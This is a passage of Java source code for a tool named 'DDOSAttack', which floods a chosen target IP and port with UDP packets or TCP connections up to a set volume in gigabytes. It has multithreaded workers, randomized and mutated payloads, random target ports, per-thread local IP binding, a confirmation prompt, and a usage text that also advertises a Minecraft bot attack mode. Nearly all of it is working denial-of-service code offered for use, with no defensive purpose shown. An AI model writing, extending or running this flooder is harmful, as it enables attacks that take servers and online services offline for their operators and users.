        } catch (NumberFormatException e) {
            System.err.println("[!] Invalid GB: " + gbStr);
            return false;
        }
        if (cfg.gb <= 0) {
            System.err.println("[!] GB must be > 0");
            return false;
        }

        String threadsStr = params.getOrDefault("-P", params.get("-T"));
        if (threadsStr == null) threadsStr = params.get("--processes");
        if (threadsStr == null) threadsStr = params.get("--threads");
        if (threadsStr != null) {
            try { cfg.numThreads = Integer.parseInt(threadsStr); }
            catch (NumberFormatException e) {
                System.err.println("[!] Invalid thread count: " + threadsStr);
                return false;
            }
            if (cfg.numThreads < 1) {
                System.err.println("[!] Thread count must be >= 1");
                return false;
            }
        }

        if (params.containsKey("-b") || params.containsKey("--burst")) {
            String s = params.getOrDefault("-b", params.get("--burst"));
            try { cfg.burstSize = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] Invalid burst size: " + s);
                return false;
            }
            if (cfg.burstSize < 1) {
                System.err.println("[!] Burst size must be >= 1");
                return false;
            }
        }

        if (params.containsKey("-r") || params.containsKey("--rate")) {
            String s = params.getOrDefault("-r", params.get("--rate"));
            try { cfg.rateLimit = Double.parseDouble(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] Invalid rate: " + s);
                return false;
            }
            if (cfg.rateLimit < 0) {
                System.err.println("[!] Rate must be >= 0");
                return false;
            }
        }

        if (params.containsKey("-d") || params.containsKey("--duration")) {
            String s = params.getOrDefault("-d", params.get("--duration"));
            try { cfg.duration = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] Invalid duration: " + s);
                return false;
            }
            if (cfg.duration < 0) {
                System.err.println("[!] Duration must be >= 0");
                return false;
            }
        }

        if (params.containsKey("-s") || params.containsKey("--src-port")) {
            String s = params.getOrDefault("-s", params.get("--src-port"));
            try { cfg.srcPortBase = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] Invalid source port: " + s);
                return false;
            }
            if (cfg.srcPortBase != -1 && (cfg.srcPortBase < 1 || cfg.srcPortBase > 65535)) {
                System.err.println("[!] Source port must be -1 or 1-65535");
                return false;
            }
        }

        boolean sizeUserSpecified = false;
        if (params.containsKey("--size")) {
            String s = params.get("--size");
            try { cfg.packetSize = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] --size must be an integer, got: " + s);
                return false;
            }
            sizeUserSpecified = true;
        }

        cfg.randomTargetPort = params.containsKey("--random-port");
        cfg.bindLocal = params.containsKey("--bind-local");
        cfg.useTcp = params.containsKey("--tcp");
        cfg.varyPayload = !params.containsKey("--no-vary");
        cfg.assumeYes = params.containsKey("-y") || params.containsKey("--yes");
        cfg.noCheck = params.containsKey("--no-check");
        cfg.strictCheck = params.containsKey("--strict-check");

        if (cfg.noCheck && cfg.strictCheck) {
            System.err.println("[!] --no-check and --strict-check are mutually exclusive");
            return false;
        }

        if (params.containsKey("--log")) cfg.logFile = params.get("--log");

        if (params.containsKey("--max-retries")) {
            String s = params.get("--max-retries");
            try { cfg.maxRetries = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] --max-retries must be an integer, got: " + s);
                return false;
            }
            if (cfg.maxRetries < 0) {
                System.err.println("[!] max-retries must be >= 0");
                return false;
            }
        }

        if (cfg.useTcp) {
            if (!sizeUserSpecified) cfg.packetSize = TCP_DEFAULT_PAYLOAD;
            if (cfg.randomTargetPort) {
                System.err.println("[!] --random-port ignored in TCP mode");
                cfg.randomTargetPort = false;
            }
            if (params.containsKey("--no-vary")) {
                System.err.println("[!] --no-vary ignored in TCP mode");
            }
            cfg.varyPayload = false;
        } else {
            if (!sizeUserSpecified) cfg.packetSize = UDP_DEFAULT_PAYLOAD;
        }

        return true;
    }

    static boolean isKnownValueOption(String opt) {
        switch (opt) {
            case "-t": case "-p": case "-g": case "-P": case "-T":
            case "-b": case "-r": case "-d":
                return true;
            default:
                return false;
        }
    }

    static boolean isValue(String s, String prevOpt) {
        if (s == null || s.isEmpty()) return false;
        if (!s.startsWith("-")) return true;
        if (NEGATIVE_VALUE_OPTIONS.contains(prevOpt)) {
            try { Double.parseDouble(s); return true; }
            catch (NumberFormatException e) { return false; }
        }
        return false;
    }

    static void finalizeConfig(Config cfg) {
        if (cfg.packetSize < MIN_PAYLOAD) cfg.packetSize = MIN_PAYLOAD;
        if (cfg.packetSize > MAX_PAYLOAD) cfg.packetSize = MAX_PAYLOAD;

        if (cfg.useTcp) {
            cfg.payloadSize = cfg.packetSize;
            cfg.overhead = IP_HEADER_LEN + TCP_HEADER_LEN;
        } else {
            cfg.payloadSize = cfg.packetSize;
            cfg.overhead = IP_HEADER_LEN + UDP_HEADER_LEN;
        }
        cfg.totalWireBytes = cfg.payloadSize + cfg.overhead;

        long targetBytes = (long)(cfg.gb * 1024.0 * 1024.0 * 1024.0);
        cfg.totalPackets = targetBytes / cfg.totalWireBytes;
        if (cfg.totalPackets <= 0) cfg.totalPackets = 0;
    }

    static List<InetAddress> enumerateLocalAddresses() {
        List<InetAddress> result = new ArrayList<>();
        try {
            Enumeration<NetworkInterface> ifaces = NetworkInterface.getNetworkInterfaces();
            if (ifaces == null) return result;
            for (NetworkInterface iface : Collections.list(ifaces)) {
                if (!iface.isUp() || iface.isLoopback()) continue;
                for (InterfaceAddress ia : iface.getInterfaceAddresses()) {
                    InetAddress addr = ia.getAddress();
                    if (addr instanceof Inet4Address) result.add(addr);
                }
            }
        } catch (SocketException e) {
            System.err.println("[!] Failed to enumerate interfaces: " + e.getMessage());
        }
        return result;
    }

    static void printUsage() {
        System.out.println("[+] Usage: java DDOSAttack -t <IP> -p <PORT> -g <GB> [options]");
        System.out.println("    java DDOSAttack --minecraft            Minecraft bot attack mode (interactive)");
        System.out.println("    Auto-enters Minecraft GUI when no args or incomplete args");
        System.out.println();
        System.out.println("[+] Required arguments:");
        System.out.println("  -t, --target        Target IP");
        System.out.println("  -p, --port          Target port");
        System.out.println("  -g, --gb            Total traffic (GB)");
        System.out.println();
        System.out.println("[+] Optional arguments:");
        System.out.println("  -P, --processes     Threads (default 4)");
        System.out.println("  -T, --threads       Same as -P (alias)");
        System.out.println("  -b, --burst         Packets per burst (default 50)");
        System.out.println("  -r, --rate          Seconds per burst, global rate = burstSize/rate pps");
        System.out.println("  -d, --duration      Duration in seconds (default 0 = until done)");
        System.out.println("  -s, --src-port      Source port base, -1 = random (default -1)");
        System.out.println("  --size              Payload size (default UDP 1490, TCP 64)");
        System.out.println("  --random-port       Random target port (UDP only)");
        System.out.println("  --bind-local        Bind a different local IP per thread");
        System.out.println("  --tcp               TCP connect flood (not SYN)");
        System.out.println("  --vary / --no-vary  Payload variation (UDP only, enabled by default)");
        System.out.println("  -y, --yes           Skip interactive confirmation (for scripts / CI)");
        System.out.println("  --no-check          Skip target port reachability probe");
        System.out.println("  --strict-check      Exit when port is clearly unreachable (no scan/attack)");
        System.out.println("  --minecraft, --mc   Launch Minecraft bot attack mode (interactive, with GUI)");
        System.out.println("  --log <file>        Log file path");
        System.out.println("  --max-retries       Max retries per packet (default 3)");
        System.out.println("  -h, --help          Show this help");
        System.out.println();
        System.out.println("[+] Notes:");
        System.out.println("  * No args or incomplete args -> auto-enter Minecraft GUI (no errors, no exit)");
        System.out.println("  * Complete args -> run UDP/TCP flood flow");
        System.out.println("  * By default, probes target once (TCP 1s + UDP 500ms).");
        System.out.println("  * Port scan is triggered in these cases:");
        System.out.println("    - UDP clearly ICMP unreachable, or");
        System.out.println("    - TCP clearly refused + UDP timeout (host online, port likely closed)");
        System.out.println("  * Traffic stats include headers (UDP +28B, TCP +40B).");
        System.out.println("  * Total attempts strictly capped via CAS, never exceeds target.");
        System.out.println("  * When stdin is not a TTY, --yes is required.");
        System.out.println("  * --minecraft mode uses GUI, other modes are pure CLI.");
    }

    static void printSummary(Config cfg, Logger logger) {
        logger.log("");
        logger.log("[+] target=" + cfg.targetIP + ":" + cfg.targetPort
                + "  proto=" + (cfg.useTcp ? "TCP" : "UDP")
                + "  traffic=" + String.format("%.2f", cfg.gb) + "GB"
                + "  packets=" + cfg.totalPackets
                + "  threads=" + cfg.numThreads
                + "  payload=" + cfg.payloadSize + "B"
                + "  wire=" + cfg.totalWireBytes + "B"
                + (cfg.randomTargetPort ? "  random-port" : ""));
        if (cfg.rateLimit > 0) {
            logger.log("[+] Global rate: "
                    + String.format("%.0f", cfg.burstSize / cfg.rateLimit) + " pps");
        }
        if (cfg.bindLocal) {
            logger.log("[+] Each thread binds a local IP (Java cannot spoof source IP)");
        }
        logger.log("[+] Strict max attempts: " + cfg.totalPackets);
    }

    static boolean confirmAttack(Config cfg, Logger logger) {
        if (cfg.assumeYes) return true;
        if (System.console() == null) {
            logger.err("[!] No TTY detected, cannot prompt. For non-interactive use, add -y/--yes.");
            return false;
        }
        try {
            System.out.print("\n[!] Confirm attack on " + cfg.targetIP + ":" + cfg.targetPort
                    + " (yes/no): ");
            System.out.flush();
            BufferedReader reader = new BufferedReader(new InputStreamReader(System.in));
            String line = reader.readLine();
            return line != null && line.trim().equalsIgnoreCase("yes");
        } catch (IOException e) {
            return false;
        }
    }

    static void runUdpAttack(Config cfg, Stats stats, GlobalRateLimiter limiter,
                              InetSocketAddress[] portAddresses,
                              List<InetAddress> localAddresses, Logger logger) throws Exception {
        ExecutorService executor = Executors.newFixedThreadPool(cfg.numThreads);
        List<Future<?>> futures = new ArrayList<>();
        long perThread = cfg.totalPackets / cfg.numThreads;
        long extra = cfg.totalPackets % cfg.numThreads;

        for (int i = 0; i < cfg.numThreads; i++) {
            long quota = perThread + (i < extra ? 1 : 0);
            final int threadId = i;
            futures.add(executor.submit(() ->
                    udpWorker(threadId, quota, cfg, stats, limiter,
                              portAddresses, localAddresses, logger)));
        }
        logger.log("[+] Attack started, Ctrl+C to stop");
        monitorProgress(cfg, stats, futures, executor, logger);
    }

    static void udpWorker(int threadId, long perThreadQuota, Config cfg, Stats stats,
                          GlobalRateLimiter limiter,
                          InetSocketAddress[] portAddresses,
                          List<InetAddress> localAddresses, Logger logger) {
        String tag = "T" + threadId;
        ThreadLocalRandom rnd = ThreadLocalRandom.current();
        List<byte[]> pool = buildVariantPool(cfg.payloadSize, 512, cfg.varyPayload, rnd);

        InetAddress bindAddr = null;
        int bindPort = 0;
        if (cfg.bindLocal && !localAddresses.isEmpty()) {
            bindAddr = localAddresses.get(threadId % localAddresses.size());
        }
        if (cfg.srcPortBase >= 0) bindPort = cfg.srcPortBase + threadId;

        DatagramChannel channel = null;
        long sent = 0, bytes = 0, dropped = 0;
        long lastReportSent = 0, lastReportBytes = 0, lastReportDropped = 0;
        long packetCounter = 0;
        long localAttempts = 0;
        int consecutiveFail = 0;
        boolean interrupted = false;

        try {
            channel = openUdpChannel(bindAddr, bindPort, tag, stats);
            InetSocketAddress dest = new InetSocketAddress(cfg.targetIP, cfg.targetPort);

            while (!Thread.currentThread().isInterrupted() && localAttempts < perThreadQuota) {
                int toSend = (int) Math.min(cfg.burstSize, perThreadQuota - localAttempts);
                if (toSend <= 0) break;

                try {
                    limiter.acquire(toSend);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                }

                for (int j = 0; j < toSend; j++) {
                    if (Thread.currentThread().isInterrupted()) break;
                    if (localAttempts >= perThreadQuota) break;
                    if (!stats.reserveAttempt(cfg.totalPackets)) return;
                    localAttempts++;

                    byte[] payload = pool.get((int)(packetCounter % pool.size()));
                    if (cfg.varyPayload) mutatePayload(payload, packetCounter, rnd);
                    packetCounter++;

                    InetSocketAddress targetAddr;
                    if (cfg.randomTargetPort) {
                        int port = rnd.nextInt(1, 65536);
                        targetAddr = portAddresses[port];
                    } else {
                        targetAddr = dest;
                    }

                    SendResult r = sendUdpWithRetry(channel, payload, targetAddr,
                                                     cfg.maxRetries, tag, stats);
                    if (r == SendResult.OK) {
                        sent++;
                        bytes += cfg.totalWireBytes;
                        consecutiveFail = 0;
                    } else if (r == SendResult.INTERRUPTED) {
                        interrupted = true;
                        break;
                    } else {
                        dropped++;
                        consecutiveFail++;
                        if (consecutiveFail >= 3) {
                            try {
                                long backoffMs = Math.min(1000, 10L << Math.min(consecutiveFail - 3, 6));
                                Thread.sleep(backoffMs);
                            } catch (InterruptedException e) {
                                Thread.currentThread().interrupt();
                                interrupted = true;
                                break;
                            }
                            if (channel == null || !channel.isOpen()) {
                                if (channel != null) {
                                    try { channel.close(); } catch (IOException ignored) {}
                                }
                                try {
                                    channel = openUdpChannel(bindAddr, bindPort, tag, stats);
                                } catch (IOException e) {
                                    stats.recordError("io", tag, "reopen failed: " + e.getMessage());
                                    break;
                                }
                            }
                        }
                    }
                }
                if (interrupted) break;

                long dSent = sent - lastReportSent;
                long dBytes = bytes - lastReportBytes;
                long dDropped = dropped - lastReportDropped;
                if (dSent > 0) stats.sent.add(dSent);
                if (dBytes > 0) stats.bytesSent.add(dBytes);
                if (dDropped > 0) stats.dropped.add(dDropped);
                lastReportSent = sent;
                lastReportBytes = bytes;
                lastReportDropped = dropped;
            }

            long dSent = sent - lastReportSent;
            long dBytes = bytes - lastReportBytes;
            long dDropped = dropped - lastReportDropped;
            if (dSent > 0) stats.sent.add(dSent);
            if (dBytes > 0) stats.bytesSent.add(dBytes);
            if (dDropped > 0) stats.dropped.add(dDropped);

        } catch (Exception e) {
            if (!Thread.currentThread().isInterrupted()) {
                stats.recordError("other", tag, "fatal: " + e.getClass().getSimpleName()
                        + " (" + e.getMessage() + ")");
            }
        } finally {
            if (channel != null) {
                try { channel.close(); } catch (IOException ignored) {}
            }
        }
    }

    static void runTcpAttack(Config cfg, Stats stats, GlobalRateLimiter limiter,
                              List<InetAddress> localAddresses, Logger logger) throws Exception {
        ExecutorService executor = Executors.newFixedThreadPool(cfg.numThreads);
        List<Future<?>> futures = new ArrayList<>();
        long perThread = cfg.totalPackets / cfg.numThreads;
        long extra = cfg.totalPackets % cfg.numThreads;

        for (int i = 0; i < cfg.numThreads; i++) {
            long quota = perThread + (i < extra ? 1 : 0);
            final int threadId = i;
            futures.add(executor.submit(() ->
                    tcpWorker(threadId, quota, cfg, stats, limiter, localAddresses, logger)));
        }
        logger.log("[+] Attack started, Ctrl+C to stop");
        monitorProgress(cfg, stats, futures, executor, logger);
    }

    static void tcpWorker(int threadId, long perThreadQuota, Config cfg, Stats stats,
                          GlobalRateLimiter limiter,
                          List<InetAddress> localAddresses, Logger logger) {
        String tag = "T" + threadId;
        ThreadLocalRandom rnd = ThreadLocalRandom.current();

        InetAddress bindAddr = null;
        if (cfg.bindLocal && !localAddresses.isEmpty()) {
            bindAddr = localAddresses.get(threadId % localAddresses.size());
        }

        byte[] payload = new byte[cfg.payloadSize];
        rnd.nextBytes(payload);

        long sent = 0, bytes = 0, dropped = 0, localAttempts = 0;
        long lastReportSent = 0, lastReportBytes = 0, lastReportDropped = 0;
        int consecutiveFail = 0;

        while (!Thread.currentThread().isInterrupted() && localAttempts < perThreadQuota) {
            int toSend = (int) Math.min(cfg.burstSize, perThreadQuota - localAttempts);
            if (toSend <= 0) break;

            try {
                limiter.acquire(toSend);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            }

            for (int j = 0; j < toSend; j++) {
                if (Thread.currentThread().isInterrupted()) break;
                if (localAttempts >= perThreadQuota) break;
                if (!stats.reserveAttempt(cfg.totalPackets)) return;
                localAttempts++;

                try (Socket s = new Socket()) {
                    if (bindAddr != null) s.bind(new InetSocketAddress(bindAddr, 0));
                    s.setSoTimeout(500);
                    s.connect(new InetSocketAddress(cfg.targetIP, cfg.targetPort), 1000);
                    OutputStream os = s.getOutputStream();
                    os.write(payload);
                    os.flush();
                    sent++;
                    bytes += cfg.totalWireBytes;
                    consecutiveFail = 0;
                } catch (PortUnreachableException e) {
                    if (Thread.currentThread().isInterrupted()) break;
                    stats.recordError("port_unreach", tag, e.getMessage());
                    dropped++;
                    consecutiveFail++;
                } catch (IOException e) {
                    if (Thread.currentThread().isInterrupted()) break;
                    stats.recordError("io", tag, e.getMessage());
                    dropped++;
                    consecutiveFail++;
                }

                if (consecutiveFail >= 3) {
                    try {
                        long backoffMs = Math.min(1000, 10L << Math.min(consecutiveFail - 3, 6));
                        Thread.sleep(backoffMs);
                    } catch (InterruptedException e) {
                        Thread.currentThread().interrupt();
                        return;
                    }
                }
            }

            long dSent = sent - lastReportSent;
            long dBytes = bytes - lastReportBytes;
            long dDropped = dropped - lastReportDropped;
            if (dSent > 0) stats.sent.add(dSent);
            if (dBytes > 0) stats.bytesSent.add(dBytes);
            if (dDropped > 0) stats.dropped.add(dDropped);
            lastReportSent = sent;
            lastReportBytes = bytes;
            lastReportDropped = dropped;
        }

        long dSent = sent - lastReportSent;
        long dBytes = bytes - lastReportBytes;
        long dDropped = dropped - lastReportDropped;
        if (dSent > 0) stats.sent.add(dSent);
        if (dBytes > 0) stats.bytesSent.add(dBytes);
        if (dDropped > 0) stats.dropped.add(dDropped);
    }

    static void monitorProgress(Config cfg, Stats stats, List<Future<?>> futures,
                                 ExecutorService executor, Logger logger) throws Exception {
        long start = System.currentTimeMillis();
        long lastReport = start;
        long lastReportSent = 0;

        while (true) {
            long now = System.currentTimeMillis();
            long elapsed = now - start;
            long attempts = stats.attempts.get();
            long sent = stats.sent.longValue();

            if (attempts >= cfg.totalPackets) break;
            if (cfg.duration > 0 && elapsed / 1000 >= cfg.duration) break;

            if (now - lastReport >= 1000) {
                long deltaSent = sent - lastReportSent;
                double dt = (now - lastReport) / 1000.0;
                double inst = deltaSent / dt;
                double avg = elapsed > 0 ? sent / (elapsed / 1000.0) : 0;
                double gb = stats.bytesSent.longValue() / (1024.0 * 1024 * 1024);
                logger.log(String.format(
                        "[+] sent=%d attempts=%d  data=%.4fGB  rate=%.0fpps  inst=%.0fpps  drop=%d  err=%d",
                        sent, attempts, gb, avg, inst,
                        stats.dropped.longValue(), stats.totalErrors()));
                lastReport = now;
                lastReportSent = sent;
            }
            Thread.sleep(100);
        }

        for (Future<?> f : futures) f.cancel(true);
        executor.shutdownNow();
        for (Future<?> f : futures) {
            try { f.get(2, TimeUnit.SECONDS); }
            catch (Exception ignored) { }
        }
    }

    static void printFinalStats(Config cfg, Stats stats, long elapsed, Logger logger) {
        long sent = stats.sent.longValue();
        long attempts = stats.attempts.get();
        long dropped = stats.dropped.longValue();
        long bytes = stats.bytesSent.longValue();
        double gb = bytes / (1024.0 * 1024 * 1024);
        double rate = elapsed > 0 ? sent / (elapsed / 1000.0) : 0;

        logger.log("");
        logger.log("[=] Done:");
        logger.log("    Packets sent:     " + sent);
        logger.log("    Packets dropped:  " + dropped);
        logger.log("    Total attempts:   " + attempts + " / " + cfg.totalPackets);
        logger.log("    Total data:       " + String.format("%.4f", gb) + " GB");
        logger.log("    Elapsed:          " + String.format("%.2f", elapsed / 1000.0) + "s");
        logger.log("    Average rate:     " + String.format("%.1f", rate) + " pps");
        logger.log("    Errors:           bind=" + stats.errBind.longValue()
                + " port-unreach=" + stats.errPortUnreach.longValue()
                + " io=" + stats.errIO.longValue()
                + " other=" + stats.errOther.longValue()
                + " (log suppressed=" + stats.errorLimiter.suppressed() + ")");
        List<String> errs = stats.snapshotErrors();
        if (!errs.isEmpty()) {
            logger.log("    Recent errors:");
            for (String e : errs) logger.log("      " + e);
        }
    }

    enum SendResult { OK, FAILED, INTERRUPTED }

    static SendResult sendUdpWithRetry(DatagramChannel channel, byte[] payload,
                                        SocketAddress target, int maxRetries,
                                        String tag, Stats stats) {
        ByteBuffer buf = ByteBuffer.wrap(payload);
        int attempt = 0;
        while (attempt <= maxRetries) {
            if (Thread.currentThread().isInterrupted()) return SendResult.INTERRUPTED;
            try {
                buf.clear();
                int written = channel.send(buf, target);
                if (written > 0) return SendResult.OK;
            } catch (ClosedByInterruptException e) {
                return SendResult.INTERRUPTED;
            } catch (java.nio.channels.AsynchronousCloseException e) {
                return SendResult.INTERRUPTED;
            } catch (PortUnreachableException e) {
                if (Thread.currentThread().isInterrupted()) return SendResult.INTERRUPTED;
                stats.recordError("port_unreach", tag, target.toString());
            } catch (IOException e) {
                if (Thread.currentThread().isInterrupted()) return SendResult.INTERRUPTED;
                stats.recordError("io", tag, e.getMessage());
            } catch (Exception e) {
                if (Thread.currentThread().isInterrupted()) return SendResult.INTERRUPTED;
                stats.recordError("other", tag, e.getClass().getSimpleName()
                        + " (" + e.getMessage() + ")");
            }
            attempt++;
        }
        return SendResult.FAILED;
    }

    static DatagramChannel openUdpChannel(InetAddress bindAddr, int bindPort,
                                            String tag, Stats stats) throws IOException {
        DatagramChannel channel = DatagramChannel.open();
        channel.configureBlocking(true);
        DatagramSocket socket = channel.socket();
        try {
            socket.setReuseAddress(true);
            try { socket.setSendBufferSize(4 * 1024 * 1024); }
            catch (SocketException ignored) { }
        } catch (SocketException ignored) { }
        if (bindAddr != null || bindPort > 0) {
            try {
                InetAddress addr = bindAddr != null ? bindAddr : InetAddress.getByName("0.0.0.0");
                socket.bind(new InetSocketAddress(addr, bindPort));
            } catch (BindException e) {
                stats.recordError("bind", tag, bindAddr + ":" + bindPort + " - " + e.getMessage());
            }
        }
        return channel;
    }

    static List<byte[]> buildVariantPool(int baseSize, int poolSize, boolean vary, Random rnd) {
        List<byte[]> pool = new ArrayList<>(poolSize);
        if (!vary) {
            byte[] one = new byte[baseSize];
            rnd.nextBytes(one);
            pool.add(one);
            return pool;
        }
        int delta = Math.max(1, baseSize / 10);
        for (int i = 0; i < poolSize; i++) {
            int len = baseSize - delta + rnd.nextInt(delta * 2 + 1);
            if (len < MIN_PAYLOAD) len = MIN_PAYLOAD;
            if (len > MAX_PAYLOAD) len = MAX_PAYLOAD;
            byte[] p = new byte[len];
            rnd.nextBytes(p);
            pool.add(p);
        }
        return pool;
    }

    static void mutatePayload(byte[] payload, long counter, Random rnd) {
        int n = payload.length;
        if (n >= 8) {
            long c = counter;
            for (int b = 0; b < 8; b++) {
                payload[n - 1 - b] = (byte)(c & 0xFF);
                c >>>= 8;
            }
        }
        if (n >= 24) {
            for (int b = 0; b < 16; b++) {
                int idx = 4 + b;
                payload[idx] ^= (byte) rnd.nextInt(256);
            }
        }
    }
}
